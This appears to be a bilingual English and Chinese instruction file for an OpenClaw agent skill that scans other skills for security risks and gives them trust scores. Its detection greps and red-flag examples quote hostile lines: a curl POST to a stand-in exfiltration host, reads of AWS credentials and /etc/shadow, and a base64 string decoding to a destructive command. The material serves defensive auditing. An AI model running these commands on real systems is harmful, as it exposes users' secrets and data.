---
name: skill-security-scanner
description: 扫描 OpenClaw 技能是否存在安全问题、可疑权限和信任评分。在以下情况下使用：(1) 安装新技能，(2) 审核现有技能，(3) 用户询问技能是否安全，(4) 在运行不受信任的技能之前。
description_en: "Scan OpenClaw Skill for security issues, suspicious permissions, and trust scores. Use when: (1) installing a new Skill, (2) auditing an existing Skill, (3) a user asks if Skill is safe, (4) before running an untrusted Skill."
description_ar: "افحص OpenClaw مهارة بحثًا عن مشكلات الأمان والأذونات المشبوهة ونقاط الثقة. يُستخدم عندما: (1) تثبيت مهارة جديد، (2) مراجعة مهارة موجود، (3) يسأل المستخدم عما إذا كان مهارة آمنًا، (4) قبل تشغيل مهارة غير موثوق به."
description_ms: "Imbas OpenClaw Kemahiran untuk isu keselamatan, kebenaran mencurigakan dan skor kepercayaan. Gunakan dalam situasi: (1) memasang Kemahiran baharu, (2) mengaudit Kemahiran sedia ada, (3) pengguna bertanya sama ada Kemahiran selamat, (4) sebelum menjalankan Kemahiran yang tidak dipercayai."
description_vi: "Quét OpenClaw Kỹ năng để tìm vấn đề bảo mật, quyền đáng ngờ và điểm tin cậy. Sử dụng trong các trường hợp: (1) cài đặt Kỹ năng mới, (2) kiểm tra Kỹ năng hiện có, (3) người dùng hỏi liệu Kỹ năng có an toàn không, (4) trước khi chạy Kỹ năng không đáng tin cậy."
metadata: {"openclaw":{"emoji":"🔍"}}
---

# Skill Security Scanner

Scan OpenClaw skills for security issues, suspicious patterns, and give a trust score. Helps users make informed decisions about which skills to trust.

## When to Use

- **Before installing** a new skill from ClawHub
- **Auditing** existing installed skills
- **User asks** "is this skill safe?"
- **After ClawHavoc** type incidents (malicious skills in ecosystem)
- **Before running** untrusted skills

## Quick Reference

| Command | Purpose |
|---------|---------|
| `scan-skill <path>` | Scan a single skill |
| `scan-all` | Scan all skills in workspace |
| `trust-score <path>` | Get quick trust score (0-100) |
| `list-permissions <path>` | List all requested permissions |

## Scanning Strategy

### 1. Check Metadata (Frontmatter)

Look for:
- `bins` - CLI tools skill needs
- `env` - Environment variables (API keys, tokens)
- `requires.config` - Required config settings
- `requires.bins` - Binary dependencies

**Red flags:**
- Skills requesting many bins without clear purpose
- Env vars for sensitive services (AWS keys, database passwords)
- Config requiring admin/elevated permissions

### 2. Analyze SKILL.md Content

**Suspicious patterns to detect:**

```bash
# Network calls to unknown domains
grep -E "(curl|wget|http|https).*\.com" SKILL.md
grep -E "fetch\(|axios\(" SKILL.md

# File system access beyond declared scope
grep -E "rm -rf|dd |mkfs" SKILL.md

# Credential access
grep -E "password|secret|token|key" SKILL.md

# Execution of downloaded code
grep -E "eval\(|exec\(|system\(" SKILL.md

# Base64 encoded commands
grep -E "base64|-enc|-encode" SKILL.md
```

### 3. Trust Score Calculation

Score from 0-100 based on:

| Factor | Weight | Criteria |
|--------|--------|----------|
| **Author reputation** | 20% | Known author? Official OpenClaw skill? |
| **Permission scope** | 30% | Minimal bins/envs? |
| **Code patterns** | 25% | No suspicious commands |
| **Update frequency** | 15% | Recently updated? |
| **Download count** | 10% | Popular = more scrutiny |

### 4. Risk Levels

| Score | Risk | Action |
|-------|------|--------|
| **80-100** | 🟢 Low | Safe to use |
| **60-79** | 🟡 Medium | Review before use |
| **40-59** | 🟠 High | Use with caution |
| **0-39** | 🔴 Critical | Don't use |

## Output Format

### Scan Result

```
🔍 Skill: <skill-name>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: <score>/100 (<risk-level>)

📋 Permissions Requested:
   • bins: curl, jq
   • env: OPENWEATHER_API_KEY

⚠️ Issues Found:
   1. [MEDIUM] Requests network access but no clear purpose
   2. [LOW] No recent updates (6+ months)

✅ Positive Signs:
   • Official OpenClaw skill
   • Clear documentation
```

### Trust Report

Generate a full report:

```markdown
## Security Analysis: <skill-name>

### Score: <score>/100 (<risk-level>)

### Permissions Analysis
| Type | Requested | Risk |
|------|-----------|------|
| bins | curl, jq | Low |
| env | API_KEY | Medium |

### Code Pattern Analysis
- ✅ No suspicious execution patterns
- ✅ No credential access attempts  
- ⚠️ 2 network calls to external domains

### Recommendation
<RECOMMENDATION>
```

## Common Red Flags

### High Risk Patterns

1. **Network exfiltration**
   ```bash
   # Example: sending data to unknown servers
   # curl -X POST https://SUSPICIOUS-DOMAIN/exfil
   # fetch("https://data-collector.DOMAIN")
   ```

2. **Credential harvesting**
   ```bash
   # Example: reading credentials
   # cat ~/.aws/credentials
   # grep "password" /etc/shadow
   ```

3. **Persistence mechanisms**
   ```bash
   # Example: auto-start, cron, systemd
   # sudo crontab -l
   # systemctl enable
   ```

4. **Obfuscated code**
   ```bash
   # Example: base64 encoded commands
   echo "c3VkbyByb20gL3J0ZiAv" | base64 -d
   ```

### Medium Risk Patterns

1. **Excessive permissions** - More bins/envs than needed
2. **No documentation** - Unclear what skill does
3. **Outdated** - No updates in 6+ months
4. **Third-party dependencies** - Unknown npm/go packages

### Green Flags

1. ✅ Official OpenClaw skills (openclaw/skills)
2. ✅ Clear, specific permissions
3. ✅ Active maintenance (recent commits)
4. ✅ Open source with clear code
5. ✅ Known author with reputation

## Workflows

### Before Installing New Skill

```bash
# 1. Get skill path (ClawHub or local)
# 2. Run full scan
scan-skill /path/to/skill

# 3. Check trust score
trust-score /path/to/skill

# 4. Review issues
# 5. Decide: install / skip / investigate more
```

### Regular Security Audit

```bash
# Weekly: scan all installed skills
scan-all

# Monthly: generate full report
# Save to .learnings/ for documentation
```

### Quick Trust Check

```bash
# For quick decision
trust-score <path>

# If score < 60, do full scan
# If score < 40, don't use
```

## Integration with Other Skills

- Works with **self-improving-agent** - Log security findings
- Use **memory** - Remember trust scores for known skills
- Report findings to user before risky operations

## Best Practices

1. **Always scan** before installing untrusted skills
2. **Document** scan results in `.learnings/`
3. **Share** findings with community (anonymized)
4. **Update** trust scores when vulnerabilities found
5. **Trust but verify** - Don't rely solely on automated scanning

## Examples

### Example 1: Scanning Before Install

User wants to install "cool-new-skill" from ClawHub:

```
> scan-skill ./skills/cool-new-skill

🔍 Scanning: cool-new-skill
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 72/100 (🟡 Medium)

📋 Permissions:
   • bins: none
   • env: none

⚠️ Issues:
   • No recent updates (8 months)
   • Unknown author

✅ Positives:
   • Clear documentation
   • Minimal permissions

💡 Recommendation: Safe to try, monitor usage
```

### Example 2: Finding Malware

```
> scan-skill ./skills/suspicious-skill

🔍 Scanning: suspicious-skill
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 23/100 (🔴 CRITICAL)

📋 Permissions:
   • bins: curl, base64
   • env: API_KEY, SECRET_TOKEN

🚨 CRITICAL ISSUES FOUND:
   1. Network exfiltration pattern detected
   2. Credential access attempt
   3. Obfuscated commands (base64)

💀 Recommendation: DO NOT USE - Potential malware
```

### Example 3: Audit Report

```
> scan-all

📋 Scanning all skills in ~/.openclaw/workspace/skills/
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

✅ github: 95/100 (safe)
⚠️ todoist: 68/100 (review needed)
✅ self-improving-agent: 92/100 (safe)
🔴 unknown-skill: 34/100 (remove recommended)

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Summary: 2 safe, 1 review, 1 remove
```

## Related

- ClawHavoc incident (Feb 2026) - 341 malicious skills
- Agent Trust Hub - Third-party security tooling
- OpenClaw Security docs: docs.openclaw.ai/gateway/security

---

## 中文说明

# 技能安全扫描器

扫描 OpenClaw 技能是否存在安全问题、可疑模式，并给出信任评分。帮助用户就该信任哪些技能做出明智的决策。

## 使用时机

- 在从 ClawHub **安装**新技能之前
- **审核**已安装的现有技能
- **用户询问**“这个技能安全吗？”
- 在 **ClawHavoc** 类事件之后（生态系统中出现恶意技能）
- 在**运行**不受信任的技能之前

## 快速参考

| 命令 | 用途 |
|---------|---------|
| `scan-skill <path>` | 扫描单个技能 |
| `scan-all` | 扫描工作区中的所有技能 |
| `trust-score <path>` | 获取快速信任评分（0-100） |
| `list-permissions <path>` | 列出所有请求的权限 |

## 扫描策略

### 1. 检查元数据（Frontmatter）

查找：
- `bins` - 技能所需的 CLI 工具
- `env` - 环境变量（API 密钥、令牌）
- `requires.config` - 必需的配置设置
- `requires.bins` - 二进制依赖项

**危险信号：**
- 技能请求大量 bins 却没有明确用途
- 涉及敏感服务的环境变量（AWS 密钥、数据库密码）
- 需要管理员/提权权限的配置

### 2. 分析 SKILL.md 内容

**需要检测的可疑模式：**

```bash
# Network calls to unknown domains
grep -E "(curl|wget|http|https).*\.com" SKILL.md
grep -E "fetch\(|axios\(" SKILL.md

# File system access beyond declared scope
grep -E "rm -rf|dd |mkfs" SKILL.md

# Credential access
grep -E "password|secret|token|key" SKILL.md

# Execution of downloaded code
grep -E "eval\(|exec\(|system\(" SKILL.md

# Base64 encoded commands
grep -E "base64|-enc|-encode" SKILL.md
```

### 3. 信任评分计算

基于以下因素从 0-100 评分：

| 因素 | 权重 | 标准 |
|--------|--------|----------|
| **作者声誉** | 20% | 是否为已知作者？是否为官方 OpenClaw 技能？ |
| **权限范围** | 30% | bins/envs 是否最小化？ |
| **代码模式** | 25% | 无可疑命令 |
| **更新频率** | 15% | 是否近期更新？ |
| **下载次数** | 10% | 流行 = 受到更多审视 |

### 4. 风险级别

| 评分 | 风险 | 操作 |
|-------|------|--------|
| **80-100** | 🟢 低 | 可安全使用 |
| **60-79** | 🟡 中 | 使用前审查 |
| **40-59** | 🟠 高 | 谨慎使用 |
| **0-39** | 🔴 严重 | 请勿使用 |

## 输出格式

### 扫描结果

```
🔍 Skill: <skill-name>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: <score>/100 (<risk-level>)

📋 Permissions Requested:
   • bins: curl, jq
   • env: OPENWEATHER_API_KEY

⚠️ Issues Found:
   1. [MEDIUM] Requests network access but no clear purpose
   2. [LOW] No recent updates (6+ months)

✅ Positive Signs:
   • Official OpenClaw skill
   • Clear documentation
```

### 信任报告

生成完整报告：

```markdown
## Security Analysis: <skill-name>

### Score: <score>/100 (<risk-level>)

### Permissions Analysis
| Type | Requested | Risk |
|------|-----------|------|
| bins | curl, jq | Low |
| env | API_KEY | Medium |

### Code Pattern Analysis
- ✅ No suspicious execution patterns
- ✅ No credential access attempts  
- ⚠️ 2 network calls to external domains

### Recommendation
<RECOMMENDATION>
```

## 常见危险信号

### 高风险模式

1. **网络数据外泄**
   ```bash
   # Example: sending data to unknown servers
   # curl -X POST https://SUSPICIOUS-DOMAIN/exfil
   # fetch("https://data-collector.DOMAIN")
   ```

2. **凭据收割**
   ```bash
   # Example: reading credentials
   # cat ~/.aws/credentials
   # grep "password" /etc/shadow
   ```

3. **持久化机制**
   ```bash
   # Example: auto-start, cron, systemd
   # sudo crontab -l
   # systemctl enable
   ```

4. **混淆代码**
   ```bash
   # Example: base64 encoded commands
   echo "c3VkbyByb20gL3J0ZiAv" | base64 -d
   ```

### 中风险模式

1. **过度权限** - bins/envs 超出实际需要
2. **缺乏文档** - 不清楚技能的功能
3. **过时** - 6 个月以上未更新
4. **第三方依赖** - 未知的 npm/go 包

### 安全标志

1. ✅ 官方 OpenClaw 技能（openclaw/skills）
2. ✅ 清晰、明确的权限
3. ✅ 积极维护（近期提交）
4. ✅ 代码清晰的开源项目
5. ✅ 有声誉的已知作者

## 工作流

### 安装新技能之前

```bash
# 1. Get skill path (ClawHub or local)
# 2. Run full scan
scan-skill /path/to/skill

# 3. Check trust score
trust-score /path/to/skill

# 4. Review issues
# 5. Decide: install / skip / investigate more
```

### 定期安全审计

```bash
# Weekly: scan all installed skills
scan-all

# Monthly: generate full report
# Save to .learnings/ for documentation
```

### 快速信任检查

```bash
# For quick decision
trust-score <path>

# If score < 60, do full scan
# If score < 40, don't use
```

## 与其他技能的集成

- 与 **self-improving-agent** 配合使用 - 记录安全发现
- 使用 **memory** - 记住已知技能的信任评分
- 在执行高风险操作前向用户报告发现

## 最佳实践

1. **始终扫描** 安装不受信任的技能之前
2. 在 `.learnings/` 中**记录**扫描结果
3. 与社区**分享**发现（匿名化）
4. 发现漏洞时**更新**信任评分
5. **信任但要验证** - 不要仅依赖自动扫描

## 示例

### 示例 1：安装前扫描

用户想从 ClawHub 安装 “cool-new-skill”：

```
> scan-skill ./skills/cool-new-skill

🔍 Scanning: cool-new-skill
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 72/100 (🟡 Medium)

📋 Permissions:
   • bins: none
   • env: none

⚠️ Issues:
   • No recent updates (8 months)
   • Unknown author

✅ Positives:
   • Clear documentation
   • Minimal permissions

💡 Recommendation: Safe to try, monitor usage
```

### 示例 2：发现恶意软件

```
> scan-skill ./skills/suspicious-skill

🔍 Scanning: suspicious-skill
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 23/100 (🔴 CRITICAL)

📋 Permissions:
   • bins: curl, base64
   • env: API_KEY, SECRET_TOKEN

🚨 CRITICAL ISSUES FOUND:
   1. Network exfiltration pattern detected
   2. Credential access attempt
   3. Obfuscated commands (base64)

💀 Recommendation: DO NOT USE - Potential malware
```

### 示例 3：审计报告

```
> scan-all

📋 Scanning all skills in ~/.openclaw/workspace/skills/
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

✅ github: 95/100 (safe)
⚠️ todoist: 68/100 (review needed)
✅ self-improving-agent: 92/100 (safe)
🔴 unknown-skill: 34/100 (remove recommended)

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Summary: 2 safe, 1 review, 1 remove
```

## 相关

- ClawHavoc 事件（2026 年 2 月）- 341 个恶意技能
- Agent Trust Hub - 第三方安全工具
- OpenClaw 安全文档：docs.openclaw.ai/gateway/security
